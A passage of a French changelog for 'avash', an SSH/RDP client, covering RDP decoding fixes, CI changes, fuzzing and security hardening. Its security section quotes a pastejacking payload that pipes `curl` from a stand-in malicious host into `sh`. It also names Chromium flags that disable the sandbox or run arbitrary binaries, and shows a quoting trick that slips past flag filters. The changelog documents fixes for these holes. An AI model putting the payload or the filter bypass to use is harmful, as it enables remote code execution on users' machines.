  PDU 249, les icônes de la barre des tâches (68×24 et 46×14) arrivent en
  ClearCodec, toute leur charge dans une région NSCodec, et IronRDP 0.9 les
  « décodait » sans erreur en laissant la région à zéro. Un rectangle noir,
  que `SurfaceToCache` emportait puis que `CacheToSurface` reposait à chaque
  redessin de la barre. Le paquet `ironrdp-graphics` rejoint les paquets
  portés avec un décodeur NSCodec écrit d'après FreeRDP (quatre plans, RLE,
  perte de couleur, YCoCg, sous-échantillonnage de la chroma). Dans la
  foulée, le parseur RLEX du paquet `ironrdp-pdu` porté lit la palette à une
  seule couleur comme FreeRDP et la spécification (un bit pour `stopIndex`,
  octet compacté conservé) : les coins unis de la barre des tâches (14×64,
  64×46) n'étaient plus refusés. Le journal du canal graphique décrit
  désormais aussi chaque image ClearCodec (couches, sous-codecs, glyphes),
  c'est lui qui a désigné NSCodec. L'enregistrement de référence
  `windows-egfx` avait le même rectangle noir dans sa barre des tâches, et
  son empreinte l'entérinait : elle change. 95 tests dans le processus RDP,
  585 dans les paquets portés, 1079 au total.
- **Les carrés gris et les blocs flous d'un bureau Windows vu à travers un
  avash Windows sont corrigés dans le décodeur.** Le magnétoscope, enregistré
  depuis l'avash Windows du contrôleur de domaine du parc pendant qu'il
  affichait `rdp-01`, rejoue le défaut sans réseau : `windows-surfaces-
  successives`, cinquième enregistrement de référence. Deux causes, toutes
  deux dans le codec RemoteFX Progressive, toutes deux tranchées en relisant
  FreeRDP, l'implémentation de référence. D'abord, quand Windows referme un
  contexte de codec et en rouvre un sur la même surface, ses premières
  tuiles sont « en différence » : elles ne portent que l'écart avec les
  coefficients déjà gardés, et le décodeur (comme IronRDP 0.9) les prenait
  pour des images complètes ; un coin de bureau inchangé devenait un carré
  gris uniforme, la dernière colonne de tuiles une bouillie de blocs. L'écart
  s'ajoute désormais à l'état, qui vit avec la surface et survit à
  `DeleteEncodingContext`. Ensuite, les paliers d'affinage (`upgrade`)
  repartaient du début des flux SRL et brut à chaque sous-bande, avec un
  décodeur SRL qui n'était pas celui de la spécification et un décalage qui
  oubliait le quantificateur de base : ils n'affinaient rien (netteté mesurée
  identique à la passe grossière) ou abîmaient. Le palier est réécrit d'après
  FreeRDP, un seul ruban par composante sur les dix bandes, LL3 en brut, et
  l'image gagne réellement en netteté (de 3,9 à 5,5 au laplacien sur
  l'enregistrement). Pour le diagnostic : `AVASH_RDP_JOURNAL_EGFX=1` fait
  décrire chaque commande du canal graphique, `--jusqu-a N` arrête le rejeu
  après N PDU pour bissecter en regardant les images, et le rejeu suit les
  redimensionnements (`ResetGraphics`). 94 tests dans le processus RDP, 880
  au total.
- **Plus de zones noires persistantes dans un bureau RDP affiché à travers
  une session RDP.** Reproduit sur un avash Windows 0.6.2 ouvert dans une
  session distante : dans son bureau `rdp-01`, le bouton OK de
  l'avertissement de connexion manquait, noir, jusqu'à ce que la souris le
  survole et que le serveur renvoie la zone — dans notre client comme dans
  FreeRDP, et notre décodeur, connecté au même serveur à la même
  résolution, l'affichait bien. La tuile se perdait donc dans WebView2 : le
  canvas 2D est une texture GPU, le GPU d'une session RDP est virtualisé, et
  chaque perte de contexte (une reconnexion suffit) efface la texture ;
  Chromium ne repeint ensuite que ce que le serveur renvoie. Le canvas est
  désormais logiciel (`willReadFrequently`), son bitmap vit en mémoire
  centrale et survit à tout : on ne fait que des `putImageData`, c'était le
  bon chemin de toute façon, sur toutes les plateformes. Un workflow
  « Essai Windows », déclenché à la main, construit l'installeur sans rien
  publier, pour éprouver un correctif sur une vraie machine avant la
  version.
- **Le magnétoscope s'enregistre depuis l'application, et se rejoue en image.**
  Des carrés noirs persistants sont signalés dans la fenêtre d'un avash
  Windows vu à travers une session RDP depuis un avash Linux, malgré le
  correctif de la 0.6.1. Pour trancher entre notre décodage et le rendu
  distant, il fallait le flux : `AVASH_RDP_ENREGISTRER=<fichier>` dans
  l'environnement d'avash fait enregistrer la session par le processus RDP
  (l'interface ne passait pas `--enregistrer`), avec un plafond réglable par
  `AVASH_RDP_ENREGISTRER_PLAFOND` (4 Mio par défaut, taillé pour une fixture,
  pas pour des minutes de flux), et `avash-rdp --rejouer <fichier> --image
  <png>` écrit l'image finale du rejeu sans réseau. L'enregistrement, qui
  contient tout ce que le serveur a affiché, naît désormais en 0600 (89
  tests dans le processus RDP, 875 au total).
- **La chaîne GitLab ne refait plus deux fois le même travail.** Un tag ne
  lance plus de pipeline (celui de la branche vient de vérifier le même
  commit, la publication est l'affaire du workflow Release de GitHub : 38
  minutes économisées par version), et une autre référence que `main` part
  du cache de `main` au lieu de compiler à froid. Les jobs tournent dans une
  image de base (`ci/Dockerfile`) construite sur le démon Docker du poste par
  le premier job du pipeline : paquets, Node 22, rustfmt, clippy, outils
  cargo et client Docker y sont figés au lieu d'être réinstallés cinq fois
  par passage. Les caches sont découpés par usage (registre, cibles,
  sidecar, npm) : un seul cache archivait plusieurs gigaoctets à la fin de
  chaque job, quatre minutes pour le job front qui n'en touchait rien. La
  conformité RDP pilote son parc xrdp sur le démon de l'hôte, plus en
  docker-in-docker : ses trois images sont construites une fois et gardées,
  ses conteneurs vivent sur un réseau Docker dédié sans rien publier, et le
  sidecar lui vient déjà compilé du job `rust`. Le job se raccorde à ce
  réseau par l'identifiant de son conteneur, pas par son nom d'hôte, que
  l'exécuteur choisit autrement : le premier passage a pendu une heure sur
  une adresse injoignable, l'attente est désormais bornée à deux secondes
  par essai. L'exécuteur passe à trois jobs en parallèle.

## [0.7.0] - 2026-09-03

- **Trois avis de sécurité de moins dans la suite bout en bout.** Les
  dépendances de test (WebdriverIO 9) traînaient `deepmerge-ts` 7
  (épuisement de pile) et `serialize-javascript` 6 (exécution de code par
  `RegExp`) sans qu'aucune version de WebdriverIO ne les corrige ; deux
  `overrides` npm imposent les versions corrigées, la suite tourne pareil.
  Restent treize avis, tous par `extract-zip`, sans correctif amont : c'est
  du code de test, jamais embarqué, et l'audit de `e2e/` ne bloque que sur
  « critique » pour cette raison.
- **La branche `main` est protégée**, sur GitHub comme sur GitLab : ni
  poussée forcée ni suppression, mainteneur compris, sans exiger de PR.
- **Un dossier créé par la modale s'attend plus longtemps, et l'échec dit ce
  qu'il voyait.** Sur l'exécuteur Windows, le scénario « + dossier » a une
  fois attendu huit secondes une ligne qui n'est pas venue, sans qu'on sache
  si la création traînait ou si le nom saisi différait. L'attente passe à
  quinze secondes et, si elle échoue, nomme les dossiers présents.
- **La clé de test SSH n'est plus une course.** Le harnais d'intégration
  générait sa clé « si le fichier n'existe pas », depuis chaque test : deux
  tests en parallèle passaient tous deux ce contrôle, ou le second lisait un
  fichier à moitié écrit, et six tests tombaient d'un coup sur « Could not
  read key » (vu en CI GitHub sur un commit qui ne touchait ni au cœur ni à
  ces tests). La clé est désormais générée une fois par processus et écrite
  par renommage ; un test à huit fils fixe le comportement (34 tests
  d'intégration, 872 au total).
- **Un répertoire existant garde ses droits.** `ecrire_atomiquement`
  resserrait à 0700 le répertoire parent de chaque fichier écrit, même quand
  il existait déjà : un export déposé dans `~/Documents` rendait `~/Documents`
  privé, sans un mot. Vu de la pire façon quand la suite de tests, lancée en
  root sur le poste du mainteneur, a passé `/tmp` en 0700 par les cas qui y
  écrivent directement, et privé tout le poste de son répertoire temporaire.
  Ne sont désormais resserrés que les répertoires d'Avash (`~/.ssh`,
  `~/.config/avash` et ses sous-répertoires) et ceux que l'écriture crée ;
  deux tests fixent les deux comportements (147 tests dans le cœur, 871 au
  total).
- **Le miroir GitLab vérifie enfin.** Un exécuteur est enregistré sur le poste
  du mainteneur (Docker privilégié, deux travaux à la fois) : la chaîne de
  `.gitlab-ci.yml`, écrite en 0.4.0, tourne pour la première fois — et ce
  premier passage a montré trois défauts qu'aucune relecture n'aurait vus :
  l'image `rust:1-bookworm` n'embarque ni `rustfmt` ni `clippy` ; Debian n'y
  fournit que Node 18, sous le plancher de stylelint et knip ; et son git 2.39
  reçoit un 401 de GitHub en HTTP/2 quand `cargo-deny` clone la base d'avis.
  La chaîne installe désormais les deux composants et Node 22, comme sur
  GitHub, force HTTP/1.1 pour ce clone, et met en cache les outils compilés
  (`tauri-driver`, `cargo-audit`, `cargo-deny`). Le job bout en bout, rejoué
  pièce par pièce dans un conteneur nu, crée aussi `/run/sshd` : lancé par
  root, le `sshd` du harnais l'exige. Ce job est ensuite mort trois fois au
  même endroit, sans message (`unknown_failure`) : GitLab est derrière le
  pare-feu applicatif de Cloudflare, qui rejetait le morceau de journal
  contenant la ligne de dpkg « Creating config file /etc/ssh/sshd_config »,
  et le runner abandonnait. Le déclencheur a été retrouvé en bissectant la
  sortie du conteneur contre le pare-feu ; le job installe désormais ses
  paquets en silence. La conformité RDP, elle, parle au parc par une
  variable `PARC_HOTE` : sur GitLab le parc tourne dans un démon
  docker-in-docker à part, et les scripts n'attendaient que `127.0.0.1`. Et
  comme un conteneur n'a pas de disposition clavier, les deux chaînes jouent
  un poste en français (`XKB_DEFAULT_LAYOUT=fr`) et le contrôle exige
  désormais la valeur exacte (`DISPOSITION_ATTENDUE=1036`), pas seulement
  autre chose que 0.
  Ce même root a fait tomber le test qui
  retire les droits d'un `known_hosts` : il lit un fichier `0o000` sans
  broncher, le test constate désormais que les droits sont appliqués avant
  d'exiger une erreur.
  Le miroir, qui avait cinquante commits de retard, est rattrapé, et son
  jeton rejoint celui de GitHub dans les secrets chiffrés du poste.
  `CONTRIBUTING.md` dit comment déclarer un autre exécuteur.
- **Les deux chaînes d'intégration lintent tout le front.** `ci.yml` et
  `.gitlab-ci.yml` passaient ESLint sur une liste énumérée de cinq fichiers
  — une trentaine de modules depuis le découpage — et sautaient stylelint,
  knip et l'audit des dépendances de la suite bout en bout, que `check.sh` et
  le hook de pré-commit jouent depuis la 0.6.2. Les deux chaînes font
  désormais exactement ce que fait la porte locale. Une poussée qui en suit
  une autre de près annule par ailleurs l'exécution devenue sans objet
  (groupes de concurrence sur `ci.yml` et `securite.yml`) : les exécuteurs
  Windows et macOS, les plus rares, vont au dernier commit. La liste des
  modules du front dans `docs/architecture.md`, le tableau des scénarios
  d'`e2e/README.md` et les compteurs de tests (869, dont 145 dans le cœur et
  62 dans l'interface) sont remis à niveau.
- **`AVASH_LANGUE` impose la langue.** Sur une machine sans la locale
  installée, la webview démarre en anglais quoi que disent `LANG` et
  `LANGUAGE` ; la variable, lue par le cœur et injectée avant le premier
  script, tranche — après un choix mémorisé, avant la locale. Le harnais
  bout en bout s'en sert sur toutes les plateformes.
- **Claude sur le dépôt GitHub.** Deux workflows installés depuis Claude Code :
  une mention `@claude` dans une issue ou une PR obtient une réponse, un
  correctif ou un résumé ; chaque PR reçoit une revue automatique en
  commentaires en ligne (les PR de Dependabot exceptées). Alignés sur les
  règles du dépôt : actions épinglées sur leur commit, permissions minimales.
- **Fuzzing guidé par la couverture.** Un crate `fuzz/` (cargo-fuzz, nightly)
  secoue les cinq parseurs qui lisent un fichier écrit par quelqu'un d'autre :
  `~/.ssh/config`, session PuTTY, sortie de `reg query`, `MobaXterm.ini`,
  asciicast. Chaque cible tourne 45 s dans le workflow Sécurité, à chaque
  poussée et chaque lundi ; en local, `fuzz/fuzz.sh`. Deux trouvailles en
  quelques secondes chacune. `Port 0` était lu comme un port, qu'OpenSSH
  refuse ; il vaut désormais « pas de port », pour l'hôte comme pour un
  rebond, et le test de mutation reçoit le fragment qui lui manquait. Et le
  décodage des noms de session PuTTY (`prod%20web`) **paniquait** sur un `%`
  suivi d'un caractère accentué — un simple nom de fichier dans
  `~/.putty/sessions` faisait tomber l'import ; il travaille désormais octet
  par octet, et n'accepte plus `%+2` comme séquence.
- **La suite bout en bout tourne aussi sous Windows.** À chaque poussée, sur
  tout ce qui ne demande pas de serveur local. Edge WebDriver ne sait plus
  lancer une application WebView2 depuis sa version 133 (« DevToolsActivePort
  file doesn't exist ») : l'application se compile avec la fonctionnalité
  `webdriver`, qui embarque un serveur WebDriver (tauri-plugin-wdio-webdriver)
  que le harnais lance et arrête à chaque fichier de scénarios. Jamais dans
  un binaire publié. Au passage, sous pilotage WebDriver, avash ne retire plus
  `WEBVIEW2_ADDITIONAL_BROWSER_ARGUMENTS` — hors pilotage, rien ne change.
  Le même chemin joue la suite **sous macOS** (WKWebView), qui n'a aucun
  pilote WebDriver : première fois que l'interface y est exercée.
- **Régression visuelle.** Un scénario compare l'accueil sur les deux
  thèmes, la palette et la modale de connexion à des captures de référence,
  pixel à pixel ; ce que les autres scénarios ne voient pas — une marge qui
  saute, une couleur de jeton qui change — rougit désormais. Les références
  sont celles de la chaîne, publiées en artefact à chaque passage.
- **Les commandes Tauri sont découpées par domaine.** `commands.rs` (2 900
  lignes) devient un répertoire : sessions, SFTP, tunnels, snippets,
  enregistrement, clés, secrets, dossiers, import, santé, et les tests à
  part ; chaque fichier importe explicitement ce qu'il prend à ses voisins,
  et `commands::x` reste le chemin de chaque commande. Le texte est repris
  tel quel.
- **Dépendances suivies.** Les quatre premières mises à jour d'actions
  proposées par Dependabot sont fusionnées ; le processus RDP passe à
  tokio-tungstenite 0.30 ; deux majeures sont écartées avec leur raison
  (x509-cert, lié aux paquets IronRDP portés ; TypeScript 7, que
  typescript-eslint n'accepte pas encore). Second lot, en une poussée :
  checkout 7, upload-artifact 7, action-gh-release 3 (toutes trois passent
  à Node 24) et codeql-action 4 — ses trois étapes ensemble, là où Dependabot
  ne proposait qu'`analyze` et `upload-sarif`, et l'analyse échouait avec un
  `init` resté en 3. Deux `Cargo.lock` orphelins dans les membres de l'espace
  de travail, que Cargo ignorait, sont retirés : ils faisaient compter à
  Scorecard des versions que personne ne construit.
- **La langue suit la locale au premier lancement** : français pour un
  système en `fr*`, anglais pour les autres, jusqu'à un choix explicite ;
  les tailles s'écrivent en Ko ou en KB, les dates en jj/mm/aa ou en ISO.
- **Finitions sur ce qui venait d'arriver.** L'enregistrement de session
  s'ouvre sur l'écran tel qu'il est au moment de démarrer, et non sur du
  noir ; deux enregistrements dans la même seconde ne se marchent plus
  dessus ; la palette liste les enregistrements, du plus récent au plus
  ancien, avec le dossier à portée de clic. La santé des hôtes survit au
  relancement et peut se sonder au démarrage, sur option, sans annonce.
  L'import reprend les bureaux RDP de MobaXterm et convertit les clés
  `.ppk` avec `puttygen` quand il est présent, au lieu de les laisser de
  côté.
- **La force des tests est mesurée par mutation.** Un premier passage de
  `cargo mutants` sur quatre modules du cœur a laissé survivre treize mutants,
  tous dans le calendrier de l'enregistreur, vérifié en forme mais pas en
  valeur ; un test contre des dates connues (1970, 29 février, an 2100) les
  tue.
- **Trois regards extérieurs sur le dépôt et deux portes de plus.** CodeQL
  (Rust et TypeScript), gitleaks sur tout l'historique et le Scorecard de
  l'OpenSSF tournent sur GitHub, Dependabot suit les quatre arbres de
  dépendances et les actions. En local, stylelint lit le CSS de la page et
  knip cherche le code mort ; `npm audit` s'ajoute aux audits Rust. Première
  moisson : deux modules du front (mise à jour automatique, panneaux
  redimensionnables) n'étaient plus chargés depuis le découpage en modules —
  chacun compilait, personne ne l'importait ; cinq dépendances déclarées mais
  jamais utilisées retirées ; trois `word-break` dépréciés remplacés.
- **macOS entre dans la chaîne.** Un job compile et teste le cœur, le
  processus RDP et l'interface sur `macos-latest` à chaque commit ; la
  release produit une image disque pour les Mac à puce Apple et l'archive
  signée que la mise à jour automatique télécharge. Sans identité de
  développeur Apple, l'application n'est pas notarisée : clic droit → Ouvrir
  au premier lancement. Pas encore éprouvée sur une machine réelle.
- **Santé des hôtes.** « Vérifier la santé des hôtes », dans la palette,
  ouvre une connexion TCP jusqu'au port de chaque hôte SSH et RDP — seize à
  la fois, chacune bornée à une seconde et demie — et la referme aussitôt :
  ni authentification, ni bannière. Le voyant de la ligne passe au vert ou au
  rouge, l'infobulle donne la latence ou la raison ; une session ouverte
  garde la priorité sur le voyant. Un hôte derrière un rebond n'est pas
  sondé, ce n'est pas lui qu'on joindrait en direct.
- **Enregistrement de session au format asciicast.** Depuis le menu
  contextuel du terminal, une session s'enregistre dans un fichier asciicast
  v2 — celui d'`asciinema`, rejouable avec `asciinema play` — sous le
  répertoire de configuration, en 0600. Seule la sortie est enregistrée, avec
  les redimensionnements ; jamais les frappes : un mot de passe tapé à
  l'aveugle n'y figure pas. Le voyant rouge de l'onglet dit que ça tourne ;
  fermer l'onglet ferme le fichier.
- **L'interface parle anglais.** Toutes les chaînes — la page comme les
  textes produits par le code, environ trois cents — sont extraites dans un
  module de traduction ; le français reste la source et la langue par défaut,
  l'anglais couvre chaque clé sous le contrôle d'un test. La bascule se fait
  dans la palette (Ctrl+K, « Switch to English ») et se mémorise.
- **Import des sessions PuTTY et MobaXterm.** Un bouton « Importer des
  sessions » lit les sessions PuTTY (`~/.putty/sessions` sous Unix, le
  registre sous Windows) et MobaXterm (`MobaXterm.ini` ou un export
  `.mxtsessions`, dossiers compris), puis propose la liste : alias
  modifiables, un hôte déjà déclaré pour le même serveur décoché d'office, les
  clés `.ppk` et les mandataires signalés plutôt que repris en silence. Seules
  les sessions SSH sont écrites, dans `~/.ssh/config` ; les mots de passe ne
  sont jamais lus.
- **Un bouton plein survolé reste lisible en thème clair.** Le survol
  éclaircissait le fond (contraste 3,98:1 avec le texte blanc, sous le seuil
  AA de 4,5:1) ; l'audit axe-core l'a vu le jour où le pointeur s'est trouvé
  sur le bouton d'accueil. Le survol fonce désormais sur fond clair, éclaircit
  sur fond sombre : 5,9:1 et plus dans les deux cas.
- **Un plancher de débit garde le décodeur UTF-8 en flux** : une régression
  algorithmique ferait échouer la suite, une machine chargée non.

## [0.6.2] - 2026-09-02

Une version de fond, sans fonctionnalité nouvelle : le panneau SFTP cesse
d'ouvrir une seconde connexion, le mot de passe n'est plus gardé en mémoire
après la connexion, les deux plus gros fichiers du projet sont découpés en
modules, la chaîne d'intégration joue enfin tous les scénarios, et quarante
tests de plus couvrent ce que seuls des commentaires décrivaient.

- **La chaîne d'intégration joue enfin tous les scénarios bout en bout.** Sept
  fichiers sur vingt et un — connexion SSH réelle, SFTP, les trois RDP, les
  onglets mixtes, « enregistrer puis connecter » — n'étaient exécutés qu'en
  local, alors que ce sont ceux qui traversent réellement les protocoles. Le
  harnais monte son sshd ; la chaîne construit désormais le serveur RDP de test
  et génère son certificat, sur GitHub comme sur GitLab.
- **Le job Windows compilait l'interface sans le front.** `generate_context!`
  de Tauri exige `web/dist` : le job échouait avant le moindre test. Le front y
  est construit d'abord.
- **Un test d'intégration échouait au hasard.** Chaque serveur SSH de test
  tirait sa propre clé sur un port éphémère, tous partagés dans un même
  `known_hosts` : un port réattribué au serveur d'un test suivant passait pour
  une interception. Une clé commune rend le port indifférent, et le test de clé
  changée retire son leurre derrière lui.
- **Une AppImage extraite était suivie par git** (`squashfs-root/`, 11 Mo)
  depuis la 0.5.0 ; retirée et ignorée. Une note de développement de l'époque
  où le projet s'appelait autrement est supprimée.
- **La clé privée générée naît en 0600.** Elle était écrite avec l'umask puis
  resserrée après coup : la fenêtre était brève, mais c'est le défaut que
  l'écriture atomique ferme déjà pour les fichiers de configuration. La
  création refuse aussi d'écraser un fichier apparu entre-temps.
- **Le processus RDP écrit ses deux fichiers d'état atomiquement.** Le fichier
  des empreintes l'était ; la liste des serveurs à canal graphique, non — une
  coupure l'aurait vidée, et chaque serveur aurait de nouveau coûté une
  reconnexion. Une fonction commune, testée, sert les deux.
- Le dossier de téléchargement par défaut suit `AVASH_HOME` comme le reste du
  cœur ; la borne de redirections du processus RDP dit le vrai nombre de tours.
- **Les chemins que seuls des commentaires décrivaient ont leurs tests.** La
  relecture complète du projet a listé les fonctions sans test direct ; elles
  en ont un. Côté processus RDP : le découpage `DOMAINE\utilisateur` et
  `utilisateur@domaine`, le format binaire des trames envoyé à l'interface
  (type, géométrie, pixels ligne par ligne, et le lot de rectangles), le
  mappage des boutons de souris, la configuration après redirection (les
  identifiants du serveur et son jeton de routage priment). Côté interface :
  la résolution des rebonds `ProxyJump` (alias, `user@hôte:port`, clé de la
  cible reprise, chaîne ordonnée, `none`) et, grâce au moteur d'exécution
  factice de Tauri, le magasin de sessions — fermer un onglet pendant la
  connexion annule l'enregistrement, fermer un onglet sans connexion en vol ne
  sème pas d'annulation, une session plus récente évince l'ancienne sans être
  close par elle, écrire vers une session inconnue est une erreur — et le
  refus d'une adresse RDP à espace avant tout lancement de processus. L'outil
  en ligne de commande, qui n'avait aucun test, est exercé comme binaire :
  `list`, absence de configuration, commande inconnue, `run` incomplet. Le
  front extrait l'expansion des chemins de dossiers, testée.
- **Le hook de pré-commit est versionné** (`scripts/hooks/pre-commit`) : il
  ne vivait que dans le `.git` d'une machine, et un clone neuf n'avait aucune
  des quatre portes en local. `git config core.hooksPath scripts/hooks`
  l'active.
- **Le parseur de `~/.ssh/config` est fuzzé par mutation.** Deux mille
  variantes d'une configuration réaliste — octets retournés, troncatures,
  fragments de mots-clés, octets hostiles — ne doivent ni le faire paniquer
  ni lui faire rendre un hôte incohérent. Première trouvaille : un espace
  collé au nom d'hôte d'un `ProxyJump` (`relais :2200`) traversait le
  découpage et rendait le rebond introuvable ; chaque morceau est rogné.
- **Le processus RDP est découpé en modules.** `rdp-sidecar/src/main.rs`
  (2 700 lignes) ne garde que le point d'entrée ; neuf modules prennent
  chacun un domaine : ligne de commande, connexion et négociation, session
  établie, confiance au serveur, canal local, entrées, trames, presse-papiers,
  capture. Chaque module de test suit le code qu'il exerce ; le texte est
  repris tel quel, seules les visibilités et les imports changent.
- **Le front est découpé en modules.** `web/main.ts` (4 200 lignes) portait
  toute l'application ; il garde le cœur — arbre des hôtes, onglets,
  terminaux, palette, amorçage — et dix-huit modules prennent chacun un
  domaine : état partagé, thème, SFTP, RDP, tunnels, snippets, dialogues,
  notifications, connexion directe, clés, menu d'hôte, dossiers, raccourcis,
  outils du terminal, verrous, barre de titre, mise à jour, panneaux. Le
  texte des sections est repris tel quel ; les seules variables mutées d'un
  module à l'autre ont rejoint l'objet `state`. Le lint, la garde et le
  contrôle couvrent désormais tous les modules, pas une liste de fichiers.
- **Le panneau SFTP n'ouvre plus de seconde connexion SSH.** Il rejouait la
  connexion complète de l'onglet — rebonds, clé d'hôte, authentification —
  pour obtenir un canal que le protocole offre sur la session existante. Il
  ouvre désormais son canal sur la session du terminal : une seule session
  côté serveur, pas de seconde authentification dans les journaux ni refusée
  par une politique de sessions, et le mot de passe n'a plus à rester en
  mémoire pour le rejeu — la cible est oubliée dès la connexion établie. Un
  test d'intégration compte les connexions vues par le serveur : une seule.
- **Les binaires de test de l'interface démarrent sous Windows.** Tauri ne
  pose son manifeste d'application que sur l'exécutable de l'application ; un
  binaire de test qui construit une application factice mourait avant `main`,
  faute des contrôles communs version 6 (bogue amont tauri-apps/tauri#13419).
  Le manifeste est désormais posé par l'éditeur de liens sur chaque
  exécutable du paquet, depuis un fichier unique.
- **Documentation remise au niveau de la 0.6.1** : version, comptes de tests,
  versions supportées dans `SECURITY.md`, trois paquets IronRDP portés et non
  deux, fichiers du chantier GNOME Remote Desktop nommés tels qu'ils existent,
  licence dans les métadonnées du bundle, liens du journal des modifications.

## [0.6.1] - 2026-09-02

- **Plus de carrés noirs quand avash est piloté à travers une session RDP.**
  Vu surtout dans le cas où un avash Windows en pilotait un autre dans une
  session RDP imbriquée : des vignettes vidéo, un canvas ou un aperçu d'onglet
  apparaissaient un instant en noir. WebView2 compose ces tuiles par le GPU,
  dont la surface est virtualisée par le protocole RDP ; la tuile peinte arrive
  parfois avant son contenu, et la double latence d'un RDP imbriqué la fait
  durer assez pour qu'on la remarque. Sous Windows, quand `GetSystemMetrics(SM_REMOTESESSION)`
  indique une session distante, avash bascule la composition de WebView2 en
  logiciel (`--disable-gpu-compositing`) — exactement l'analogue du
  `WEBKIT_DISABLE_COMPOSITING_MODE` déjà posé sous Linux. Aucun effet sur un
  écran physique, où le GPU sert normalement. Une valeur
  `WEBVIEW2_ADDITIONAL_BROWSER_ARGUMENTS` héritée de l'environnement n'est pas
  reprise : avash en prend le contrôle entier (voir « Sécurité »).

- **La fusion des rectangles à redessiner ignorait les paires qui se
  chevauchent.** Passé le plafond de rectangles, le processus RDP fusionne la
  paire dont l'union gaspille le moins de surface. Or deux rectangles qui se
  recouvrent ont une union *plus petite* que la somme de leurs aires : la
  soustraction non signée s'enroulait, la paire recevait un coût quasi infini
  et n'était jamais choisie — c'est pourtant la plus rentable à fusionner. En
  compilation de test, la même soustraction paniquait. Le calcul est saturé à
  zéro, avec un test qui reproduit le cas.

- **L'annonce « port jeton » du processus RDP est analysée par une fonction
  pure, testée.** Un port hors plage ou un jeton manquant sont refusés avec un
  message clair ; et quand le processus s'arrête sans rien annoncer, c'est la
  dernière ligne de son diagnostic qui remonte, pas un message générique.

### Sécurité

- **Le collage applicatif passe enfin par le « bracketed paste ».** Ctrl+Maj+V
  et « Coller » du menu écrivaient les octets bruts du presse-papiers dans le
  terminal distant, court-circuitant l'encadrement `ESC[200~…ESC[201~` que le
  shell distant demande. Une page web piégée pouvait ainsi déposer
  `commande\ncurl http://malveillant|sh\n` dans le presse-papiers et faire
  exécuter la seconde ligne à l'insu de l'utilisateur (pastejacking). Le collage
  passe désormais par `term.paste()`, qui applique l'encadrement, et tout
  collage multi-ligne demande confirmation.
- **avash ne défère plus à `WEBVIEW2_ADDITIONAL_BROWSER_ARGUMENTS`.**
  `--remote-debugging-port`, `--no-sandbox`, `--renderer-cmd-prefix` et
  consorts, posés dans cette variable, arment un débogueur distant, désactivent
  le bac à sable ou font exécuter un binaire arbitraire par la webview — un
  pied local en ferait un pivot. En expurger les drapeaux connus ne suffit pas :
  Chromium redécoupe la ligne de commande après coup, et `--no-sand"box` passe
  n'importe quel filtre avant d'être recomposé. avash impose donc sa propre
  valeur en session distante et retire la variable partout ailleurs.
  Symétriquement, sous Linux, un `WEBKIT_INSPECTOR_SERVER` hérité est
  neutralisé — sauf sous pilotage WebDriver (`TAURI_WEBVIEW_AUTOMATION`), où
  cette variable est le canal de commande de WebKitWebDriver lui-même : la
  retirer là coupait la suite bout en bout.
- **Les traces `AVASH_RDP_TRACE` ne remontent plus à l'interface.** Elles
  portent le mot de passe en clair (CredSSP) ; depuis le journal de diagnostic,
  l'interface captait `stderr` et l'affichait dans l'incrustation de fermeture —
  le secret pouvait partir dans une capture d'écran jointe à un rapport de bug.
  Elles vont maintenant dans un fichier dédié en `0600`, dont seul le chemin est
  annoncé. Ce fichier porte un nom imprévisible (aléa de 64 bits, pas seulement
  le PID) et s'ouvre en `create_new` + `O_NOFOLLOW` : `/tmp` est inscriptible
  par tous, et un nom devinable ouvert en simple `create` aurait suivi un lien
  symbolique planté d'avance par un autre compte — jusqu'au fichier de son
  choix (CWE-59).
- **Poignée de main WebSocket du processus RDP durcie.** Chaque validation se
  fait désormais dans sa propre tâche (un client muet ne bloque plus la file —
  c'était un déni de service par une page web ou un processus local), l'origine
  est vérifiée en refusant par défaut — seuls `localhost` et le schéma
  `tauri://` passent, quelle qu'en soit la casse ; `file://`, `null` ou `data:`
  sont rejetés au lieu d'être admis faute d'être reconnus —, et le jeton est
  comparé en temps constant.
- **La chaîne d'intégration ferme trois portes de plus.** `cargo deny check
  advisories` est enfin appelé (la section `[advisories]` ne servait à rien),
  `cargo audit` échoue désormais sur les défauts de sûreté (`--deny unsound`),
  `npm audit` couvre le front (le vrai périmètre de confiance), et le code
  spécifique Windows de l'interface est compilé et testé en CI au lieu de ne
  l'être qu'à la publication.

### Performance

- **Moins d'allocations sur le chemin chaud du décodage graphique.** Le message
  multi-rectangles réserve sa capacité d'avance (fini le doublement d'un tampon
  multi-mégaoctets, image après image), la conversion BGRA→RGBA aussi — et,
  pour la sortie ClearCodec, elle se fait sur place, sans second tampon plein
  écran par image —, et le drapeau de trace n'est plus relu de l'environnement
  à chaque PDU. Côté
  interface, le rectangle du canvas n'est plus recalculé à chaque mouvement de
  souris (un reflow forcé jusqu'à mille fois par seconde), mais mémorisé et
  invalidé au besoin.

## [0.6.0] - 2026-09-01

- **Le canal graphique fonctionne aussi avec Windows.** Éprouvé contre deux
  serveurs réels — un contrôleur de domaine et un hôte RDP —, dont le bureau
  s'affiche désormais intégralement par ce chemin. Il fallait pour cela quatre
  choses que la 0.5.0 n'avait pas :

  - **ClearCodec**, que Windows emploie pour l'essentiel de son dessin. Le
    décodeur d'IronRDP lisait `shortVBarYOn` et `shortVBarYOff` dans l'ordre
    inverse de la spécification : `yOn` sur huit bits dépassant presque toujours
    `yOff` sur six, le contrôle de cohérence rejetait *chaque* image. Le paquet
    `ironrdp-pdu` est donc porté à son tour. Le test amont qui couvrait cette
    fonction encodait le même défaut — son attente était dérivée de la même
    lecture inversée — et passait donc au vert pendant que le codec refusait
    tout.

  - **Le cache de surfaces**, que Windows sollicite massivement : six cent
    quarante et une reprises pour dix-huit dépôts sur une seule ouverture de
    session. Le compteur de points de destination est un entier seize bits ; lu
    sur huit, il valait presque toujours zéro et le bureau s'affichait troué.

  - **Le progressif affiné par paliers de qualité** (`TILE_FIRST` puis
    `TILE_UPGRADE`), là où GNOME Remote Desktop se contente de tuiles simples.
    L'état de chaque tuile est conservé dans le domaine des fréquences, la
    transformée en ondelettes travaillant sur une copie.

  - **Les remplissages unis et les recopies entre surfaces**, plus le
    rattachement de surface à une sortie mise à l'échelle.

- **Le processus RDP annonce ses capacités même face à un serveur muet.** La
  boucle de capture n'écrivait qu'à la réception d'un PDU ; un serveur Windows
  qui attend le canal graphique n'envoie plus rien du tout, et l'annonce ne
  partait jamais. Le silence est précisément le moment où il faut parler.

- Une session Windows réelle est **enregistrée au magnétoscope**. Avec celle de
  GNOME Remote Desktop, elle couvre hors ligne les deux moitiés disjointes du
  décodeur graphique, et alimente le fuzzing par mutation.

- **Trois cent soixante-treize tests supplémentaires ne s'exécutaient nulle
